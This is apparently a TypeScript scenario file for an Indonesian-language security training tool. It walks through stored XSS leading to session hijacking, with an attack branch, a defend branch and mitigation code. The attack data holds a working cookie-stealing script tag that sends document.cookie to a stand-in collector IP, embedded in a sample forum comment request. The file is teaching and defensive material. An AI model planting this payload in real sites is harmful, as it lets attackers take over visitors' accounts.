import type { ScenarioDefinition } from "@/types/scenario";

const XSS_HEAD =
  "POST /api/comments HTTP/1.1\nHost: forum.example.com\nContent-Type: application/json";
const XSS_BODY = '{"comment":"Bagus! <script>fetch(\'https://198.51.100.99/?c=\'+document.cookie)</script>"}';
const XSS_TOKEN = "<script>fetch('https://198.51.100.99/?c='+document.cookie)</script>";
const XSS_IDX = XSS_BODY.indexOf(XSS_TOKEN);

export const xssSessionHijackScenario: ScenarioDefinition = {
  id: "xss-session-hijack",
  name: "Stored XSS",
  subtitle: "Injeksi skrip & pembajakan sesi",
  category: "web",
  severity: "high",
  primaryPhase: 4,
  tags: ["OWASP A03", "CWE-79", "MITRE T1185"],
  overview: {
    fullName: "Stored Cross-Site Scripting (XSS) ke Pembajakan Sesi",
    description:
      "Penyerang menyimpan payload HTML/JavaScript berbahaya di basis data aplikasi (misalnya kolom komentar). Setiap korban yang membuka halaman tersebut akan mengeksekusi skrip di browser-nya dan mengirim cookie sesi ke server penyerang.",
    facts: [
      { label: "Kategori", value: "Web / AppSec (OWASP A03)" },
      { label: "Kelemahan", value: "CWE-79 (Improper Neutralization)" },
      { label: "ATT&CK", value: "T1185 (Browser Session Hijacking)" },
      { label: "Vektor", value: "Komentar HTML tanpa escaping" },
      { label: "Mitigasi", value: "Output Encoding + CSP + HttpOnly" },
    ],
  },
  legend: [
    { tone: "amber", label: "Payload Skrip" },
    { tone: "red", label: "Eksekusi / Curi Cookie" },
    { tone: "green", label: "Diblokir CSP / Escaped" },
    { tone: "violet", label: "Alert CSP / SIEM" },
  ],
  mitigation: {
    title: "Lakukan HTML escaping otomatis + Cookie HttpOnly + CSP ketat",
    language: "typescript",
    vulnerableSnippet: `// Rentan: menyuntikkan input mentah ke DOM
commentBox.innerHTML = comment.text;`,
    secureSnippet: `// Aman: render sebagai teks murni + Cookie HttpOnly + header CSP
commentBox.textContent = comment.text;
// Set-Cookie: session=...; HttpOnly; Secure; SameSite=Lax
// Content-Security-Policy: default-src 'self'; script-src 'self'`,
    explanation:
      "Rendering dengan textContent/JSX escaping mencegah tag <script> dieksekusi sebagai kode. Flag HttpOnly membuat document.cookie tidak terbaca JavaScript, dan CSP memblokir skrip inline maupun pengiriman ke domain luar.",
  },
  branches: {
    attack: {
      nodes: ["attacker", "internet", "web-server", "database", "victim-browser", "c2-server"],
      nodeLabels: {
        attacker: { name: "Penyerang", address: "198.51.100.44" },
        internet: { name: "Internet", address: "Jalur Publik" },
        "web-server": { name: "Forum Web", address: "203.0.113.10" },
        database: { name: "DB Komentar", address: "10.0.20.30" },
        "victim-browser": { name: "Browser Korban", address: "192.0.2.15" },
        "c2-server": { name: "Server Kolektor", address: "198.51.100.99" },
      },
      latency: {
        "attacker-internet": 0.015,
        "internet-web-server": 0.018,
        "web-server-database": 0.003,
        "victim-browser-internet": 0.015,
        "internet-c2-server": 0.016,
      },
      steps: [
        {
          index: 0,
          title: "Simpan Payload XSS ke Server",
          summary: "Penyerang mengirim komentar berisi tag <script>",
          detail:
            "Penyerang mengirim payload JavaScript di kolom komentar tanpa sanitasi, lalu Forum Web menyimpannya apa adanya ke basis data.",
          killChainPhase: 3,
          focusNodes: ["attacker", "internet", "web-server", "database"],
          nodeStates: {
            attacker: { badge: "INJEKSI", tone: "attacker" },
            database: { badge: "TERSIMPAN", tone: "target" },
          },
          facts: [
            { label: "Endpoint", value: "POST /api/comments" },
            { label: "Payload", value: "<script>fetch(...)</script>" },
          ],
        },
        {
          index: 1,
          title: "Korban Memuat Halaman Terinfeksi",
          summary: "Browser korban mengeksekusi skrip secara otomatis",
          detail:
            "Saat korban membuka thread forum, server merender komentar mentah ke HTML. Browser korban tidak dapat membedakan kode aplikasi asli dengan skrip penyerang.",
          killChainPhase: 4,
          focusNodes: ["victim-browser", "internet", "web-server"],
          nodeStates: {
            "victim-browser": { badge: "EKSEKUSI JS", tone: "compromised" },
          },
          facts: [
            { label: "Konteks", value: "Origin forum.example.com" },
            { label: "Akses DOM", value: "document.cookie terbaca" },
          ],
        },
        {
          index: 2,
          title: "Cookie Sesi Dieksfiltrasi",
          summary: "Token sesi korban dikirim ke Server Kolektor",
          detail:
            "Karena cookie tidak memiliki atribut HttpOnly, skrip membaca document.cookie dan mengirimkannya ke server milik penyerang.",
          killChainPhase: 7,
          focusNodes: ["victim-browser", "internet", "c2-server"],
          nodeStates: {
            "c2-server": { badge: "SESI DICURI", tone: "attacker" },
          },
          facts: [
            { label: "Dampak", value: "Account Takeover (ATO)" },
            { label: "Data Bocor", value: "session=eyJ..." },
          ],
        },
      ],
      events: [
        {
          id: "xss-atk-1",
          stepIndex: 0,
          type: "packet",
          from: "attacker",
          via: ["internet"],
          to: "web-server",
          tone: "amber",
          packetLabel: "POST /api/comments (<script>...)",
          row: {
            no: 1,
            timeSec: 0.0,
            source: "198.51.100.44",
            destination: "203.0.113.10",
            protocol: "HTTPS",
            info: "POST /api/comments payload Stored XSS",
            sizeLabel: "294 B",
            status: "suspicious",
          },
          inspector: {
            kind: "http",
            seenOn: "Tepi Publik → Forum Web",
            direction: "request",
            rawHead: XSS_HEAD,
            rawBody: XSS_BODY,
            highlights: [
              {
                start: XSS_HEAD.length + 2 + XSS_IDX,
                end: XSS_HEAD.length + 2 + XSS_IDX + XSS_TOKEN.length,
                label: "Payload Stored XSS",
                tone: "danger",
                explanation:
                  "Tag <script> akan dieksekusi di browser setiap pengunjung halaman jika dirender langsung ke HTML.",
              },
            ],
          },
        },
        {
          id: "xss-atk-2",
          stepIndex: 0,
          type: "packet",
          from: "web-server",
          to: "database",
          tone: "amber",
          packetLabel: "INSERT INTO comments (mentah)",
          quick: true,
          row: {
            no: 2,
            timeSec: 0.036,
            source: "203.0.113.10",
            destination: "10.0.20.30",
            protocol: "PGSQL",
            info: "Menyimpan string <script> tanpa sanitasi",
            sizeLabel: "180 B",
            status: "suspicious",
          },
        },
        {
          id: "xss-atk-3",
          stepIndex: 1,
          type: "packet",
          from: "web-server",
          via: ["internet"],
          to: "victim-browser",
          tone: "red",
          packetLabel: "200 OK (HTML mengandung <script>)",
          row: {
            no: 3,
            timeSec: 1.12,
            source: "203.0.113.10",
            destination: "192.0.2.15",
            protocol: "HTTPS",
            info: "HTML halaman forum menyisipkan komentar berbahaya",
            sizeLabel: "4.2 KB",
            status: "exploit",
          },
        },
        {
          id: "xss-atk-4",
          stepIndex: 2,
          type: "packet",
          from: "victim-browser",
          via: ["internet"],
          to: "c2-server",
          tone: "red",
          packetLabel: "GET /?c=session=eyJ... (Exfil)",
          row: {
            no: 4,
            timeSec: 1.18,
            source: "192.0.2.15",
            destination: "198.51.100.99",
            protocol: "HTTPS",
            info: "Skrip mengirim document.cookie korban ke kolektor penyerang",
            sizeLabel: "212 B",
            status: "exploit",
          },
        },
      ],
      outro: {
        title: "Sesi Korban Berhasil Dibajak",
        subtitle: "Skrip berjalan di origin tepercaya aplikasi",
        summary:
          "Tanpa output encoding, HttpOnly cookie, dan CSP, satu komentar berbahaya cukup untuk mengambil alih akun seluruh pengunjung halaman.",
        facts: [
          { label: "Akar Masalah", value: "innerHTML / HTML mentah" },
          { label: "Perbaikan", value: "Escaping + CSP + HttpOnly" },
        ],
      },
    },
    defend: {
      nodes: ["attacker", "waf", "web-server", "victim-browser", "siem"],
      nodeLabels: {
        attacker: { name: "Penyerang", address: "198.51.100.44" },
        waf: { name: "WAF", address: "203.0.113.5" },
        "web-server": { name: "Forum Web", address: "203.0.113.10" },
        "victim-browser": { name: "Browser Korban", address: "192.0.2.15" },
        siem: { name: "SIEM / SOC", address: "10.0.99.50" },
      },
      latency: {
        "attacker-waf": 0.015,
        "waf-web-server": 0.004,
        "web-server-victim-browser": 0.02,
        "victim-browser-siem": 0.018,
      },
      steps: [
        {
          index: 0,
          title: "HTML Escaped & Header CSP Aktif",
          summary: "<script> diubah menjadi &lt;script&gt;",
          detail:
            "Aplikasi melakukan encoding entitas HTML saat render dan mengirim header Content-Security-Policy serta cookie HttpOnly.",
          killChainPhase: 4,
          focusNodes: ["web-server", "victim-browser"],
          nodeStates: {
            "web-server": { badge: "ESCAPED + CSP", tone: "defense" },
            "victim-browser": { badge: "AMAN", tone: "defense" },
          },
          facts: [
            { label: "Encoding", value: "&lt;script&gt; tampil sebagai teks" },
            { label: "Cookie Flag", value: "HttpOnly; Secure" },
          ],
        },
        {
          index: 1,
          title: "Laporan Pelanggaran CSP Terkirim",
          summary: "Browser menolak eksekusi & melapor ke endpoint report",
          detail:
            "Kalaupun ada celah injeksi markup, CSP memblokir inline script dan connect-src 'self' mencegah eksfiltrasi sambil mengirim telemetry ke SIEM.",
          killChainPhase: 7,
          focusNodes: ["victim-browser", "siem"],
          nodeStates: {
            siem: { badge: "CSP REPORT", tone: "defense" },
          },
          facts: [
            { label: "Eksekusi Skrip", value: "Diblokir" },
            { label: "Kebocoran Cookie", value: "0 byte" },
          ],
        },
      ],
      events: [
        {
          id: "xss-def-1",
          stepIndex: 0,
          type: "packet",
          from: "web-server",
          via: ["waf"],
          to: "victim-browser",
          tone: "green",
          packetLabel: "200 OK (Escaped + CSP + HttpOnly)",
          row: {
            no: 1,
            timeSec: 0.0,
            source: "203.0.113.10",
            destination: "192.0.2.15",
            protocol: "HTTPS",
            info: "Komentar di-escape aman + header CSP aktif",
            sizeLabel: "4.3 KB",
            status: "blocked",
          },
        },
        {
          id: "xss-def-2",
          stepIndex: 1,
          type: "alert",
          from: "victim-browser",
          to: "siem",
          tone: "violet",
          packetLabel: "CSP Violation Report → SIEM",
          row: {
            no: 2,
            timeSec: 0.045,
            source: "192.0.2.15",
            destination: "10.0.99.50",
            protocol: "HTTPS",
            info: "CSP memblokir inline script & eksfiltrasi",
            sizeLabel: "320 B",
            status: "blocked",
          },
          inspector: {
            kind: "telemetry",
            sensor: "Browser Content Security Policy",
            action: "BLOCK",
            severity: "medium",
            ruleId: "CSP-INLINE-BLOCK",
            ruleName: "Blokir Inline Script & Outbound Exfil",
            matchedInput: "script-src 'self'; connect-src 'self'",
            explanation:
              "Output encoding menonaktifkan tag HTML, HttpOnly menyembunyikan cookie dari JS, dan CSP menjadi jaring pengaman terakhir di browser.",
          },
        },
      ],
      outro: {
        title: "XSS Dicegah Berlapis",
        subtitle: "Output encoding + CSP + HttpOnly menghentikan pembajakan",
        summary:
          "Dengan tiga lapis pertahanan ini, payload komentar hanya tampil sebagai teks biasa dan sesi pengguna tetap terlindungi.",
        facts: [
          { label: "Lapisan 1", value: "Contextual HTML Escaping" },
          { label: "Lapisan 2 & 3", value: "HttpOnly Cookie + CSP" },
        ],
      },
    },
  },
};
